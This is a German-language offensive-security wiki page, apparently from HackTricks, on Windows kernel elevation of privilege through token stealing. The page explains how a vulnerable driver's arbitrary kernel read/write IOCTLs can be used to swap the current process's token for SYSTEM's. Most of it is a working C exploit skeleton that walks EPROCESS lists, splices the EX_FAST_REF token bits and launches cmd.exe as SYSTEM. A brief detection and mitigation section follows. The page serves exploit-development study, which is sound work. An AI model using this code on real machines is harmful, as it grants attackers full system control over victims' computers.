# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows-Kernel-EoP: Token-Stealing mit beliebigem Kernel-Lese-/Schreibzugriff

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Wenn ein anfälliger Treiber einen IOCTL bereitstellt, der einem Angreifer beliebige Lese- und/oder Schreibzugriffe auf den Kernel ermöglicht, lässt sich eine Rechteausweitung auf NT AUTHORITY\SYSTEM häufig durch das Stehlen eines SYSTEM-Zugriffstokens erreichen. Bei dieser Technik wird der Token-Zeiger aus dem EPROCESS eines SYSTEM-Prozesses in das EPROCESS des aktuellen Prozesses kopiert.<sup>[[2]](#references)</sup>

Warum es funktioniert:
- Jeder Prozess verfügt über eine EPROCESS-Struktur, die (neben anderen Feldern) ein Token enthält (eigentlich eine EX_FAST_REF auf ein Tokenobjekt).
- Der SYSTEM-Prozess (PID 4) verfügt über ein Token mit aktivierten sämtlichen Berechtigungen.
- Wenn das EPROCESS.Token des aktuellen Prozesses durch den SYSTEM-Token-Zeiger ersetzt wird, wird der aktuelle Prozess sofort als SYSTEM ausgeführt.<sup>[[1]](#references)</sup>

> Die Offsets in EPROCESS unterscheiden sich je nach Windows-Version. Ermittle sie dynamisch (Symbole) oder verwende versionsspezifische Konstanten. Beachte außerdem, dass EPROCESS.Token ein EX_FAST_REF ist (die unteren 3 Bits sind Referenzzähler-Flags).

## <span class="translation-source-anchor" id="high-level-steps"></span>Schritte im Überblick

1) Finde die Basisadresse von ntoskrnl.exe und ermittle die Adresse von PsInitialSystemProcess.
   - Rufe im Benutzermodus NtQuerySystemInformation(SystemModuleInformation) oder EnumDeviceDrivers auf, um die Basen der geladenen Treiber abzurufen.
   - Addiere den Offset von PsInitialSystemProcess (aus Symbolen oder durch Reverse Engineering ermittelt) zur Kernel-Basisadresse, um dessen Adresse zu erhalten.
2) Lies den Zeiger an PsInitialSystemProcess aus → dies ist ein Kernel-Zeiger auf das EPROCESS von SYSTEM.
3) Lies aus dem SYSTEM-EPROCESS die Offsets von UniqueProcessId und ActiveProcessLinks aus, um die doppelt verkettete Liste der EPROCESS-Strukturen (ActiveProcessLinks.Flink/Blink) zu durchlaufen, bis du das EPROCESS findest, dessen UniqueProcessId GetCurrentProcessId() entspricht. Speichere beide:
   - EPROCESS_SYSTEM (für SYSTEM)
   - EPROCESS_SELF (für den aktuellen Prozess)
4) Lies den SYSTEM-Tokenwert aus: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Maskiere die unteren 3 Bits aus: Token_SYS_masked = Token_SYS & ~0xF (üblicherweise ~0xF oder ~0x7, je nach Build; unter x64 werden die unteren 3 Bits verwendet – Maske 0xFFFFFFFFFFFFFFF8).
5) Option A (üblich): Übernimm die unteren 3 Bits deines aktuellen Tokens und füge sie an den SYSTEM-Zeiger an, damit der eingebettete Referenzzähler konsistent bleibt.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Schreibe Token_NEW mithilfe deines Kernel-Schreibzugriffs zurück an (EPROCESS_SELF + TokenOffset).
7) Dein aktueller Prozess läuft jetzt als SYSTEM. Optional kannst du eine neue Instanz von cmd.exe oder powershell.exe starten, um dies zu überprüfen.<sup>[[1]](#references)</sup>

## Pseudocode

Unten finden Sie ein Grundgerüst, das nur zwei IOCTLs eines anfälligen Treibers verwendet: einen zum Lesen von 8 Byte aus dem Kernel und einen zum Schreiben von 8 Byte in den Kernel. Ersetzen Sie diese durch die Schnittstelle Ihres Treibers.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Offsets: Verwenden Sie WinDbg mit `dt nt!_EPROCESS` und den PDB-Dateien des Zielsystems oder einen Laufzeitsymbol-Loader, um die korrekten Offsets zu ermitteln. Übernehmen Sie Offsets nicht ungeprüft als feste Werte.
- Maske: Unter x64 ist das Token ein EX_FAST_REF; die unteren 3 Bits enthalten den Referenzzähler. Wenn Sie die ursprünglichen unteren Bits Ihres Tokens beibehalten, vermeiden Sie unmittelbare Inkonsistenzen beim Referenzzähler.
- Stabilität: Erhöhen Sie vorzugsweise die Berechtigungen des aktuellen Prozesses. Wenn Sie einen kurzlebigen Hilfsprozess höherstufen, verlieren Sie möglicherweise SYSTEM, sobald dieser beendet wird.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Erkennung und Abwehr
- Das Laden nicht signierter oder nicht vertrauenswürdiger Treiber von Drittanbietern, die leistungsstarke IOCTLs bereitstellen, ist die eigentliche Ursache.
- Die Kernel-Treiber-Sperrliste (HVCI/CI), DeviceGuard und Regeln zur Reduzierung der Angriffsfläche können das Laden anfälliger Treiber verhindern.
- EDR kann verdächtige IOCTL-Sequenzen überwachen, mit denen beliebige Lese- und Schreibzugriffe sowie Token-Austausche ausgeführt werden.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [HTB Reaper: Format-String-Leak + Stack-BOF → VirtualAlloc-ROP (RCE) und Kernel-Token-Diebstahl](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows Kernel ExploitDev (Beispiele zum Token-Diebstahl)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
